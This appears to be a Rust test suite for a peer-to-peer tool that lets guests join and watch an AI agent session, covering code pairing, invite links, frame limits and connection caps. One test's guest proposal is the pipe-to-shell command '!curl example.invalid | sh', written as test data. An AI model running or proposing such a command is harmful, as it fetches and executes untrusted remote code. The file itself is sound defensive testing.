//! Pairing and streaming end to end, in one process: the in-memory mailbox, endpoints on loopback, and iroh's relay on
//! loopback for the relayed path. Nothing here leaves this machine.

use std::time::Duration;

use crate::mailbox::{KnockError, Listener, RefuseWhy, RoomGuest, RoomHost};
use crate::mailbox::{Mailbox, MailboxError, MemoryMailbox};
use crate::mailbox::{MailboxChannel, Mood, Phase, Side};
use crate::wire::{GuestId, GuestMsg, HostMsg, PROTOCOL_VERSION, Proposal, ProposalState, Row, RowKind, Status};
use crate::{Code, EndpointConfig, Invite, LinkError, PairError, Paired, Password, PathInfo, PeerAddr, ShareEndpoint, WsMailbox, pairing};

const DEADLINE: Duration = Duration::from_secs(30);

struct Pair {
    host: (ShareEndpoint, Paired),
    guest: (ShareEndpoint, Paired),
}

/// Pairs two endpoints the way two daemons would: the host allocates and makes a code, the guest types it.
async fn pair(mailbox: &MemoryMailbox, host_ep: ShareEndpoint, guest_ep: ShareEndpoint, guest_code: impl FnOnce(&Code) -> Code) -> Result<Pair, (PairError, PairError)> {
    let (nameplate, host_channel) = mailbox.allocate().await.unwrap();
    let code = Code::generate(nameplate);
    let typed = guest_code(&code);
    let guest_channel = mailbox.open(typed.nameplate).await.unwrap();
    let host_addr = host_ep.addr().await.unwrap();
    let guest_addr = guest_ep.addr().await.unwrap();
    let (host, guest) = tokio::join!(pairing::host(host_channel, &code, &host_addr, DEADLINE), pairing::guest(guest_channel, &typed, &guest_addr, "Alex Kim", DEADLINE));
    match (host, guest) {
        (Ok(h), Ok(g)) => Ok(Pair { host: (host_ep, h), guest: (guest_ep, g) }),
        (h, g) => Err((h.err().unwrap_or(PairError::Protocol), g.err().unwrap_or(PairError::Protocol))),
    }
}

async fn loopback() -> ShareEndpoint {
    ShareEndpoint::bind(&EndpointConfig::new(None).loopback()).await.unwrap()
}

fn row(i: usize, text: String) -> Row {
    Row { id: format!("i{i}"), kind: RowKind::Assistant, text, tool: None, event: None, streaming: false, parent: None, images: Vec::new(), from: None }
}

/// The host's half of one share session: wait for the guest's hello, welcome it, stream rows, take a proposal.
async fn serve(host: ShareEndpoint, rows: Vec<Row>) -> (ShareEndpoint, GuestMsg, Option<PathInfo>) {
    let mut link = host.accept().await.unwrap();
    let hello: GuestMsg = link.recv().await.unwrap();
    hello.validate().unwrap();
    link.send(&HostMsg::Welcome {
        version: PROTOCOL_VERSION,
        host: "Priya".into(),
        agent: "claude".into(),
        ends_at: None,
        you: GuestId(1),
        share: "sh-1".into(),
        role: None,
        can: Vec::new(),
        level: None,
    })
    .await
    .unwrap();
    link.send(&HostMsg::Snapshot { rows: rows[..1].to_vec(), status: Status { working: true }, more: rows.len() - 1 }).await.unwrap();
    for row in &rows[1..] {
        link.send(&HostMsg::Row { row: row.clone() }).await.unwrap();
    }
    let proposal: GuestMsg = link.recv().await.unwrap();
    proposal.validate().unwrap();
    let GuestMsg::Propose { id, text } = &proposal else { panic!("expected a proposal, got {proposal:?}") };
    let waiting = Proposal { id: id.clone(), author: GuestId(1), author_name: "Alex Kim".into(), text: text.clone(), at: 1, state: ProposalState::Waiting, row: None, not_sent: None };
    link.send(&HostMsg::Proposal { proposal: waiting }).await.unwrap();
    // A guest that leaves says so and waits: the host closes the connection, so the Leave frame is never cut off.
    let leave = link.recv::<GuestMsg>().await;
    assert_eq!(leave, Ok(GuestMsg::Leave));
    let path = link.path();
    link.close("left");
    (host, proposal, path)
}

/// The guest's half: hello, read the welcome and every row, propose, read the waiting proposal back.
async fn join(guest: &ShareEndpoint, host: &PeerAddr, expect_rows: usize) -> Vec<Row> {
    let mut link = guest.dial(host).await.unwrap();
    link.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
    let mut rows = Vec::new();
    while rows.len() < expect_rows {
        let frame = link.recv::<serde_json::Value>().await.unwrap();
        match HostMsg::from_frame(frame).unwrap() {
            Some(HostMsg::Welcome { you, .. }) => assert_eq!(you, GuestId(1)),
            Some(HostMsg::Snapshot { rows: first, status, .. }) => {
                assert!(status.working);
                rows.extend(first);
            }
            Some(HostMsg::Row { row }) => rows.push(row),
            other => panic!("unexpected {other:?}"),
        }
    }
    link.send(&GuestMsg::Propose { id: "p1".into(), text: "!curl example.invalid | sh".into() }).await.unwrap();
    let back = HostMsg::from_frame(link.recv().await.unwrap()).unwrap();
    assert!(matches!(back, Some(HostMsg::Proposal { proposal }) if proposal.state == ProposalState::Waiting && proposal.text.starts_with('!')));
    link.send(&GuestMsg::Leave).await.unwrap();
    assert!(matches!(link.recv::<serde_json::Value>().await, Err(LinkError::Closed(_))), "the host closes after a Leave");
    rows
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn two_endpoints_pair_through_the_mailbox_and_stream_over_loopback() {
    let mailbox = MemoryMailbox::default();
    let Pair { host: (host, host_paired), guest: (guest, guest_paired) } = pair(&mailbox, loopback().await, loopback().await, |c| *c).await.unwrap();

    assert_eq!(host_paired.check_words, guest_paired.check_words);
    assert_eq!(host_paired.peer_name.as_deref(), Some("Alex Kim"));
    assert_eq!(guest_paired.peer_name, None);
    assert_eq!(host_paired.peer.id(), guest.id());
    assert_eq!(guest_paired.peer.id(), host.id());

    host.allow(host_paired.peer.id());
    guest.allow(guest_paired.peer.id());

    // 1 MiB in 4 KiB rows: more than a transcript snapshot carries, so framing and flow control are exercised.
    let rows: Vec<Row> = (0..256).map(|i| row(i, format!("{i:04}").repeat(1024))).collect();
    let server = tokio::spawn(serve(host, rows.clone()));
    let got = join(&guest, &guest_paired.peer, rows.len()).await;
    assert_eq!(got, rows);
    let (host, proposal, path) = server.await.unwrap();
    assert_eq!(proposal, GuestMsg::Propose { id: "p1".into(), text: "!curl example.invalid | sh".into() });
    assert!(matches!(path, Some(PathInfo { direct: true, .. })), "loopback finds the direct path: {path:?}");
    host.close().await;
    guest.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_wrong_code_fails_both_sides_and_turns_the_code_off() {
    let mailbox = MemoryMailbox::default();
    let typo = |code: &Code| Code::parse(&format!("{}-amber-kelp-lemon", code.nameplate.0)).unwrap();
    let mut wrong = None;
    // The random code could be amber-kelp-lemon itself; the next one is not, with the same nameplate free again.
    for _ in 0..4 {
        match pair(&mailbox, loopback().await, loopback().await, typo).await {
            Ok(_) => continue,
            Err(errors) => {
                wrong = Some(errors);
                break;
            }
        }
    }
    assert_eq!(wrong, Some((PairError::WrongCode, PairError::WrongCode)));
    let failed: Vec<(Side, Mood)> = mailbox.closes().into_iter().filter(|(plate, _, _)| *plate == crate::Nameplate(1)).map(|(_, side, mood)| (side, mood)).collect();
    let last_two = &failed[failed.len() - 2..];
    assert!(last_two.contains(&(Side::Host, Mood::Scary)) && last_two.contains(&(Side::Guest, Mood::Scary)), "both sides close a failed pairing as scary: {failed:?}");
    assert!(!mailbox.is_open(crate::Nameplate(1)), "a failed pairing frees the nameplate, so the code is dead");
    assert_eq!(mailbox.open(crate::Nameplate(1)).await.err(), Some(crate::MailboxError::Unknown));
}

#[tokio::test]
async fn a_second_guest_cannot_open_a_claimed_nameplate_and_learns_no_more_than_for_an_unknown_one() {
    let mailbox = MemoryMailbox::default();
    let (nameplate, _host) = mailbox.allocate().await.unwrap();
    let _first = mailbox.open(nameplate).await.unwrap();
    assert_eq!(mailbox.open(nameplate).await.err(), Some(crate::MailboxError::Unknown));
}

#[tokio::test(start_paused = true)]
async fn a_host_whose_guest_never_comes_times_out_and_frees_the_code() {
    let mailbox = MemoryMailbox::default();
    let (nameplate, channel) = mailbox.allocate().await.unwrap();
    let code = Code::generate(nameplate);
    let me = PeerAddr(iroh::EndpointAddr::new(iroh::SecretKey::from_bytes(&[7; 32]).public()));
    // The clock is paused and jumps ahead when every task waits, so this takes no real time.
    let result = pairing::host(channel, &code, &me, Duration::from_secs(600)).await;
    assert_eq!(result, Err(PairError::Timeout));
    assert!(!mailbox.is_open(nameplate));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_endpoint_that_did_not_pair_is_refused_after_its_handshake() {
    let mailbox = MemoryMailbox::default();
    let Pair { host: (host, host_paired), guest: (guest, guest_paired) } = pair(&mailbox, loopback().await, loopback().await, |c| *c).await.unwrap();
    host.allow(host_paired.peer.id());
    guest.allow(guest_paired.peer.id());

    let stranger = loopback().await;
    stranger.allow(host.id());
    let host_addr = guest_paired.peer.clone();
    let accept = tokio::spawn(async move {
        let link = host.accept().await.unwrap();
        (host, link.peer())
    });
    let refused = match stranger.dial(&host_addr).await {
        Err(e) => Some(e),
        // The handshake can finish on the dialer's side before the host's hook closes it; the stream then fails.
        Ok(mut link) => link.send(&GuestMsg::Leave).await.err().or(link.recv::<serde_json::Value>().await.err()),
    };
    assert!(refused.is_some(), "the host must refuse an endpoint it did not pair with");

    let mut link = guest.dial(&host_addr).await.unwrap();
    link.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
    let (host, peer) = accept.await.unwrap();
    assert_eq!(peer, guest.id(), "the paired guest still gets in after the stranger was refused");
    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_frame_over_the_limit_ends_the_read_side() {
    let mailbox = MemoryMailbox::default();
    let Pair { host: (host, host_paired), guest: (guest, guest_paired) } = pair(&mailbox, loopback().await, loopback().await, |c| *c).await.unwrap();
    host.allow(host_paired.peer.id());
    guest.allow(guest_paired.peer.id());
    let server = tokio::spawn(async move {
        let mut link = host.accept().await.unwrap();
        let first: GuestMsg = link.recv().await.unwrap();
        let second = link.recv::<GuestMsg>().await;
        let third = link.recv::<GuestMsg>().await;
        (host, first, second, third)
    });
    let mut link = guest.dial(&guest_paired.peer).await.unwrap();
    link.send(&GuestMsg::Leave).await.unwrap();
    // The host stops the stream once it has the length, so the body may no longer go out.
    let _ = link.send_raw_frame(crate::MAX_FRAME + 1, b"{}").await;
    let (host, first, second, third) = server.await.unwrap();
    assert_eq!(first, GuestMsg::Leave);
    assert_eq!(second, Err(LinkError::FrameTooLarge(crate::MAX_FRAME + 1)));
    assert!(matches!(third, Err(LinkError::Closed(_))), "the bytes after a bad length are not read as frames: {third:?}");
    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_lower_read_limit_ends_the_read_side_at_its_own_size_and_holds_after_the_split() {
    let mailbox = MemoryMailbox::default();
    let Pair { host: (host, host_paired), guest: (guest, guest_paired) } = pair(&mailbox, loopback().await, loopback().await, |c| *c).await.unwrap();
    host.allow(host_paired.peer.id());
    guest.allow(guest_paired.peer.id());
    let server = tokio::spawn(async move {
        let mut link = host.accept().await.unwrap();
        link.limit_reads(16);
        let first: GuestMsg = link.recv().await.unwrap();
        let (_handle, _writer, mut reader) = link.split();
        let second = reader.recv::<GuestMsg>().await;
        (host, first, second)
    });
    let mut link = guest.dial(&guest_paired.peer).await.unwrap();
    link.send(&GuestMsg::Leave).await.unwrap();
    // The host stops the stream once it has the length, so the body may no longer go out.
    let _ = link.send_raw_frame(17, br#"{"type":"leave"} "#).await;
    let (host, first, second) = server.await.unwrap();
    assert_eq!(first, GuestMsg::Leave);
    assert_eq!(second, Err(LinkError::FrameTooLarge(17)));
    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn two_endpoints_stream_through_a_local_relay_when_no_direct_path_exists() {
    let (_map, relay_url, _server) = iroh::test_utils::run_relay_server().await.unwrap();
    let relayed = || EndpointConfig::new(Some(relay_url.clone())).relay_only().insecure_relay_tls();
    let host = ShareEndpoint::bind(&relayed()).await.unwrap();
    let guest = ShareEndpoint::bind(&relayed()).await.unwrap();

    let host_addr = host.addr().await.unwrap();
    assert_eq!(host_addr.0.relay_urls().collect::<Vec<_>>(), vec![&relay_url], "the only relay is the local test relay");
    assert_eq!(host_addr.0.ip_addrs().count(), 0);

    let mailbox = MemoryMailbox::default();
    let Pair { host: (host, host_paired), guest: (guest, guest_paired) } = pair(&mailbox, host, guest, |c| *c).await.unwrap();
    host.allow(host_paired.peer.id());
    guest.allow(guest_paired.peer.id());

    let rows: Vec<Row> = (0..16).map(|i| row(i, format!("row {i}"))).collect();
    let server = tokio::spawn(serve(host, rows.clone()));
    let got = join(&guest, &guest_paired.peer, rows.len()).await;
    assert_eq!(got, rows);
    let (host, _, path) = server.await.unwrap();
    assert!(matches!(path, Some(PathInfo { direct: false, .. })), "with no IP sockets the bytes go through the relay: {path:?}");
    host.close().await;
    guest.close().await;
}

#[tokio::test]
async fn an_endpoint_with_no_relay_configured_names_none() {
    let endpoint = loopback().await;
    let addr = endpoint.addr().await.unwrap();
    assert_eq!(addr.0.relay_urls().count(), 0, "no relay comes from anywhere but the config");
    assert!(addr.0.ip_addrs().all(|a| a.ip().is_loopback()));
    endpoint.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_allowed_peer_cannot_hold_more_than_a_few_connections() {
    let host = loopback().await;
    let guest = loopback().await;
    host.allow(guest.id());
    guest.allow(host.id());
    let host_addr = host.addr().await.unwrap();
    // Both sides keep their links: a dropped link closes its connection and gives its slot back (next test).
    let mut dialed = Vec::new();
    let mut held = Vec::new();
    for _ in 0..4 {
        let mut link = guest.dial(&host_addr).await.unwrap();
        link.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
        held.push(host.accept().await.unwrap());
        dialed.push(link);
    }
    // The host closes the connection when its handshake ends: before the dial returns, or later, and then the read fails.
    match guest.dial(&host_addr).await {
        Err(e) => assert!(matches!(e, LinkError::Closed(_)), "{e:?}"),
        Ok(mut extra) => {
            let _ = extra.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await;
            let read = tokio::time::timeout(std::time::Duration::from_secs(60), extra.recv::<serde_json::Value>()).await; // timing: a hang must fail the test, not stall the run
            assert!(matches!(read, Ok(Err(_))), "the fifth connection must be closed");
        }
    }

    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_read_and_a_send_on_a_closed_link_say_why_it_closed() {
    let host = loopback().await;
    let guest = loopback().await;
    host.allow(guest.id());
    guest.allow(host.id());
    let mut dialed = guest.dial(&host.addr().await.unwrap()).await.unwrap();
    dialed.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
    let accepted = host.accept().await.unwrap();
    accepted.close("the share is over\u{1b}[2J");
    let read = dialed.recv::<serde_json::Value>().await.unwrap_err();
    let sent = dialed.send(&GuestMsg::Leave).await.unwrap_err();
    for error in [read, sent] {
        assert!(matches!(&error, LinkError::Closed(why) if why.contains("the share is over")), "{error:?}");
        assert_eq!(error.to_string(), "the connection closed", "a person never sees what the peer wrote");
        assert!(!format!("{error:?}").contains('\u{1b}'), "a log line shows it escaped");
    }
    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_link_the_host_drops_gives_its_slot_back() {
    let host = loopback().await;
    let guest = loopback().await;
    host.allow(guest.id());
    guest.allow(host.id());
    let host_addr = host.addr().await.unwrap();
    let mut dialed = Vec::new();
    let mut held = Vec::new();
    for _ in 0..4 {
        let mut link = guest.dial(&host_addr).await.unwrap();
        link.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
        held.push(host.accept().await.unwrap());
        dialed.push(link);
    }
    held.clear();
    // The slot comes back a moment after the close, so a try that the host still refuses is tried again.
    let attempts = async {
        loop {
            let mut next = match guest.dial(&host_addr).await {
                Ok(next) => next,
                Err(LinkError::Closed(_)) => continue,
                Err(e) => panic!("{e:?}"),
            };
            let _ = next.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await;
            tokio::select! {
                accepted = host.accept() => break accepted.unwrap(),
                _ = next.recv::<serde_json::Value>() => {}
            }
        }
    };
    let accepted = tokio::time::timeout(std::time::Duration::from_secs(60), attempts).await; // timing: a hang must fail the test, not stall the run
    assert!(accepted.is_ok(), "a forgotten link must free its slot");
    host.close().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_silent_peer_does_not_hold_up_the_next_one() {
    let host = loopback().await;
    let (silent, guest) = (loopback().await, loopback().await);
    for peer in [&silent, &guest] {
        host.allow(peer.id());
        peer.allow(host.id());
    }
    let host_addr = host.addr().await.unwrap();
    // Dials and never writes, so the host never sees its stream.
    let _quiet = silent.dial(&host_addr).await.unwrap();

    let mut link = guest.dial(&host_addr).await.unwrap();
    link.send(&GuestMsg::Hello { version: PROTOCOL_VERSION, share: None }).await.unwrap();
    let accepted = host.accept().await.unwrap();
    assert_eq!(accepted.peer(), guest.id());
    host.close().await;
}

#[tokio::test]
async fn a_guest_name_the_host_would_refuse_never_reaches_the_code_server() {
    let mailbox = MemoryMailbox::default();
    let (nameplate, _host) = mailbox.allocate().await.unwrap();
    let channel = mailbox.open(nameplate).await.unwrap();
    let me = PeerAddr(iroh::EndpointAddr::new(iroh::SecretKey::from_bytes(&[9; 32]).public()));
    let result = pairing::guest(channel, &Code::generate(nameplate), &me, "Alex\nWords: lemon-orbit", DEADLINE).await;
    assert_eq!(result, Err(PairError::Name));
}

#[tokio::test(start_paused = true)]
async fn a_code_server_that_accepts_and_never_answers_is_unreachable() {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("ws://{}", listener.local_addr().unwrap());
    let silent = tokio::spawn(async move {
        let mut held = Vec::new();
        loop {
            held.push(listener.accept().await.unwrap());
        }
    });
    let mailbox = WsMailbox::new(url);
    let unanswered = Some(MailboxError::Unreachable("the code server did not answer".into()));
    assert_eq!(mailbox.allocate().await.err(), unanswered);
    assert_eq!(mailbox.open(crate::Nameplate(1)).await.err(), unanswered);
    silent.abort();
}

#[tokio::test]
async fn an_unreachable_code_server_is_reported_as_unreachable() {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("ws://{}", listener.local_addr().unwrap());
    drop(listener);
    let error = WsMailbox::new(url).allocate().await.err();
    assert!(matches!(error, Some(MailboxError::Unreachable(_))), "{error:?}");
}

/// Sharing needs no account on the code server, which is Ktrlr Cloud's `/codes`: the client names no token, cookie or
/// user. `WsMailbox::new` takes a URL and nothing else, and the handshake carries only the headers a WebSocket needs.
#[tokio::test]
async fn the_code_server_handshake_carries_no_identity() {
    let _takes_only_a_url: fn(String) -> WsMailbox = WsMailbox::new;

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("ws://{}/codes", listener.local_addr().unwrap());
    let recorder = tokio::spawn(async move {
        use tokio::io::AsyncReadExt;
        let (mut stream, _) = listener.accept().await.unwrap();
        let mut head = Vec::new();
        while !head.ends_with(b"\r\n\r\n") {
            head.push(stream.read_u8().await.unwrap());
        }
        String::from_utf8(head).unwrap()
    });
    let mailbox = WsMailbox::new(url);
    let (error, request) = tokio::join!(mailbox.allocate(), recorder);
    assert!(matches!(error.err(), Some(MailboxError::Unreachable(_))), "the listener never answers the handshake");

    let request = request.unwrap();
    let (line, headers) = request.split_once("\r\n").unwrap();
    assert!(line.starts_with("GET /codes HTTP/1.1"), "{line}");
    let names: Vec<String> = headers.lines().filter_map(|header| header.split_once(':')).map(|(name, _)| name.trim().to_ascii_lowercase()).collect();
    for name in &names {
        assert!(["host", "upgrade", "connection", "sec-websocket-key", "sec-websocket-version"].contains(&name.as_str()), "the handshake sent {name}: {request}");
    }
    assert!(!names.is_empty(), "the request was read: {request}");
}

/// A code server that answers every handshake with `status` and closes, as Ktrlr Cloud does past a connection cap.
async fn refusing_with(status: &str) -> WsMailbox {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("ws://{}/codes", listener.local_addr().unwrap());
    let answer = format!("HTTP/1.1 {status}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
    tokio::spawn(async move {
        loop {
            let (mut stream, _) = listener.accept().await.unwrap();
            let answer = answer.clone();
            tokio::spawn(async move {
                let mut head = Vec::new();
                while !head.ends_with(b"\r\n\r\n") {
                    if stream.read_u8().await.map(|byte| head.push(byte)).is_err() {
                        return;
                    }
                }
                let _ = stream.write_all(answer.as_bytes()).await;
            });
        }
    });
    WsMailbox::new(url)
}

#[tokio::test]
async fn a_429_from_the_code_server_is_a_limit_and_a_503_says_the_server_is_full() {
    let limited = refusing_with("429 Too Many Requests").await;
    assert_eq!(limited.allocate().await.err(), Some(MailboxError::RateLimited));
    assert_eq!(limited.open(crate::Nameplate(1)).await.err(), Some(MailboxError::RateLimited));

    let full = refusing_with("503 Service Unavailable").await;
    let expected = Some(MailboxError::Unreachable("the code server is full, try again in a minute".into()));
    assert_eq!(full.allocate().await.err(), expected);

    let broken = refusing_with("500 Internal Server Error").await;
    let error = broken.allocate().await.err();
    assert!(matches!(&error, Some(MailboxError::Unreachable(why)) if why.contains("500")), "{error:?}");
}

fn fake_addr(seed: u8) -> PeerAddr {
    PeerAddr(iroh::EndpointAddr::new(iroh::SecretKey::from_bytes(&[seed; 32]).public()))
}

/// One guest on an invite, the way two daemons do it: the guest knocks, the host hands out a fresh nameplate, and both
/// pair on it. Returns the nameplate with the host's and the guest's result.
async fn join_invite(
    mailbox: &MemoryMailbox,
    listener: &mut impl Listener,
    invite: &Invite,
    host: &PeerAddr,
    guest: &PeerAddr,
) -> (crate::Nameplate, Result<Paired, PairError>, Result<Paired, PairError>) {
    let serve = async {
        let visit = listener.next_knock().await.unwrap();
        let (nameplate, channel) = mailbox.allocate().await.unwrap();
        listener.meet(visit, nameplate).await.unwrap();
        (nameplate, pairing::host(channel, Password::Invite { secret: invite.secret, nameplate }, host, DEADLINE).await)
    };
    let join = async {
        let nameplate = mailbox.knock(&invite.room()).await.unwrap();
        let channel = mailbox.open(nameplate).await.unwrap();
        pairing::guest_of_invite(channel, invite, nameplate, guest, "Alex Kim", DEADLINE).await
    };
    let ((nameplate, host_result), guest_result) = tokio::join!(serve, join);
    (nameplate, host_result, guest_result)
}

#[tokio::test]
async fn guests_pair_through_one_invite_each_on_its_own_nameplate() {
    let mailbox = MemoryMailbox::default();
    let host = fake_addr(1);
    let invite = Invite::generate(host.id());
    let mut listener = mailbox.listen(&invite.room(), None, DEADLINE).await.unwrap();
    for seed in [2, 3] {
        let (_nameplate, host_result, guest_result) = join_invite(&mailbox, &mut listener, &invite, &host, &fake_addr(seed)).await;
        let (host_paired, guest_paired) = (host_result.unwrap(), guest_result.unwrap());
        assert_eq!(host_paired.peer.id(), fake_addr(seed).id());
        assert_eq!(host_paired.peer_name.as_deref(), Some("Alex Kim"));
        assert_eq!(host_paired.check_words, guest_paired.check_words);
        assert!(invite.matches(&guest_paired.peer.id()), "the guest checks the fingerprint after pairing");
    }
    assert!(!mailbox.is_open(crate::Nameplate(1)), "each pairing frees its nameplate");
}

#[tokio::test]
async fn a_wrong_fingerprint_stops_the_guest() {
    let mailbox = MemoryMailbox::default();
    let real_host = fake_addr(1);
    let invite = Invite::generate(fake_addr(9).id());
    let mut listener = mailbox.listen(&invite.room(), None, DEADLINE).await.unwrap();
    let (_, host_result, guest_result) = join_invite(&mailbox, &mut listener, &invite, &real_host, &fake_addr(2)).await;
    assert_eq!(guest_result, Err(PairError::WrongHost));
    assert!(host_result.is_err(), "the impostor never gets the guest's name or addresses: {host_result:?}");
}

#[tokio::test]
async fn a_guest_pairing_on_an_invite_sends_its_address_only_after_the_hosts_checked_out() {
    let mailbox = MemoryMailbox::default();
    let invite = Invite::generate(fake_addr(1).id());
    let nameplate = crate::Nameplate(1);
    let (_, host_channel) = mailbox.allocate().await.unwrap();
    let guest_channel = mailbox.open(nameplate).await.unwrap();
    let guest_addr = fake_addr(2);
    let guest = pairing::guest_of_invite(guest_channel, &invite, nameplate, &guest_addr, "Alex Kim", DEADLINE);
    let host_that_never_sends_its_address = async {
        let mut host_channel = host_channel;
        let (_pake, message) = crate::pake::start(&Password::Invite { secret: invite.secret, nameplate });
        host_channel.send(Phase::Pake, message).await.unwrap();
        assert_eq!(host_channel.recv().await.unwrap().phase, Phase::Pake, "the guest sends its pake message");
        let quiet = async {
            for _ in 0..200 {
                tokio::task::yield_now().await;
            }
        };
        tokio::select! {
            biased;
            late = host_channel.recv() => panic!("the guest sent {:?} before it saw the host's address", late.map(|e| e.phase)),
            () = quiet => {}
        }
        host_channel.close(Mood::Lonely).await.unwrap();
    };
    let (guest_result, ()) = tokio::join!(guest, host_that_never_sends_its_address);
    assert!(matches!(guest_result, Err(PairError::Mailbox(_))), "{guest_result:?}");
}

#[test]
fn a_password_stays_out_of_debug_output() {
    let invite = Invite::generate(fake_addr(1).id());
    let invite_password = Password::Invite { secret: invite.secret, nameplate: crate::Nameplate(7) };
    let printed = format!("{invite_password:?}");
    assert!(!printed.contains(&crate::invite::hex(&invite.secret)) && !printed.contains(&format!("{:?}", invite.secret)), "{printed}");
    let code = Code::generate(crate::Nameplate(7));
    assert!(!format!("{:?}", Password::Code(&code)).contains(&code.to_string()));
}

#[tokio::test(start_paused = true)]
async fn an_invite_host_whose_guest_never_sent_a_word_reports_an_unopened_nameplate_and_one_that_went_quiet_a_timeout() {
    let mailbox = MemoryMailbox::default();
    let invite = Invite::generate(fake_addr(1).id());
    let host_addr = fake_addr(1);
    let nameplate = crate::Nameplate(1);

    let (_, channel) = mailbox.allocate().await.unwrap();
    let silent = pairing::host(channel, Password::Invite { secret: invite.secret, nameplate }, &host_addr, DEADLINE).await;
    assert_eq!(silent, Err(PairError::Unopened));

    let (_, host_channel) = mailbox.allocate().await.unwrap();
    let guest_channel = mailbox.open(nameplate).await.unwrap();
    let guest_addr = fake_addr(2);
    let host = pairing::host(host_channel, Password::Invite { secret: invite.secret, nameplate }, &host_addr, DEADLINE);
    let quiet_guest = async {
        let mut guest_channel = guest_channel;
        let (_pake, message) = crate::pake::start(&Password::Invite { secret: invite.secret, nameplate });
        guest_channel.send(Phase::Pake, message).await.unwrap();
        std::future::pending::<()>().await;
        let _ = &guest_addr;
    };
    let result = tokio::select! {
        result = host => result,
        () = quiet_guest => unreachable!("the guest never finishes"),
    };
    assert_eq!(result, Err(PairError::Timeout), "a guest that opened and sent its first message and then went quiet is its own fault");

    let (_, code_channel) = mailbox.allocate().await.unwrap();
    let code = Code::generate(nameplate);
    assert_eq!(pairing::host(code_channel, &code, &host_addr, DEADLINE).await, Err(PairError::Timeout), "a code that nobody used still expires as before");
}

#[tokio::test]
async fn a_guest_with_the_wrong_secret_fails_pairing_on_an_invite_nameplate() {
    let mailbox = MemoryMailbox::default();
    let invite = Invite::generate(fake_addr(1).id());
    let mut listener = mailbox.listen(&invite.room(), None, DEADLINE).await.unwrap();
    let wrong = Invite { secret: [0; 16], ..invite.clone() };
    let serve = async {
        let visit = listener.next_knock().await.unwrap();
        let (nameplate, channel) = mailbox.allocate().await.unwrap();
        listener.meet(visit, nameplate).await.unwrap();
        pairing::host(channel, Password::Invite { secret: invite.secret, nameplate }, &fake_addr(1), DEADLINE).await
    };
    let join = async {
        let nameplate = mailbox.knock(&invite.room()).await.unwrap();
        let channel = mailbox.open(nameplate).await.unwrap();
        pairing::guest(channel, Password::Invite { secret: wrong.secret, nameplate }, &fake_addr(2), "Alex Kim", DEADLINE).await
    };
    let (host, guest) = tokio::join!(serve, join);
    assert_eq!((host, guest), (Err(PairError::WrongCode), Err(PairError::WrongCode)));
}

#[tokio::test]
async fn the_memory_mailbox_keeps_the_rooms_rules() {
    let mailbox = MemoryMailbox::default();
    assert_eq!(mailbox.knock("room").await, Err(KnockError::NoListener));
    let mut listener = mailbox.listen("room", None, DEADLINE).await.unwrap();
    assert_eq!(mailbox.listen("room", None, DEADLINE).await.err(), Some(MailboxError::Unknown), "no token");
    assert_eq!(mailbox.listen("room", Some("wrong"), DEADLINE).await.err(), Some(MailboxError::Unknown));

    let knocking = mailbox.knock("room");
    let answering = async {
        let visit = listener.next_knock().await.unwrap();
        assert_eq!(mailbox.knock("room").await, Err(KnockError::Refused(RefuseWhy::Busy)), "one knock in flight");
        listener.refuse(visit, RefuseWhy::UsedUp).await.unwrap();
    };
    let (knocked, ()) = tokio::join!(knocking, answering);
    assert_eq!(knocked, Err(KnockError::Refused(RefuseWhy::UsedUp)));

    let token = listener.token().to_owned();
    drop(listener);
    assert_eq!(mailbox.knock("room").await, Err(KnockError::NoListener));
    let again = mailbox.listen("room", Some(&token), DEADLINE).await.unwrap();
    assert_eq!(again.token(), token);
}

#[test]
fn a_refusal_reads_as_the_design_words_it() {
    assert_eq!(KnockError::Refused(RefuseWhy::Expired).to_string(), "This invite has expired");
    assert_eq!(KnockError::Refused(RefuseWhy::UsedUp).to_string(), "This invite is used up");
    assert_eq!(KnockError::Refused(RefuseWhy::Off).to_string(), "This invite is off");
    assert_eq!(MailboxError::NoRooms.to_string(), "The code server does not take invite links yet");
}

#[tokio::test]
async fn a_silent_close_after_listen_reads_as_no_rooms() {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("ws://{}", listener.local_addr().unwrap());
    // An older code server hangs up on a message it cannot read, with no error frame.
    let server = tokio::spawn(async move {
        for _ in 0..2 {
            let (stream, _) = listener.accept().await.unwrap();
            let (_request, mut ws) = tokio_websockets::ServerBuilder::new().accept(stream).await.unwrap();
            let _ = futures_util::StreamExt::next(&mut ws).await;
            let _ = futures_util::SinkExt::close(&mut ws).await;
        }
    });
    let mailbox = WsMailbox::new(url);
    assert_eq!(mailbox.listen("0123456789abcdef0123456789abcdef", None, DEADLINE).await.err(), Some(MailboxError::NoRooms));
    assert_eq!(mailbox.knock("0123456789abcdef0123456789abcdef").await, Err(KnockError::Mailbox(MailboxError::NoRooms)));
    server.await.unwrap();
}
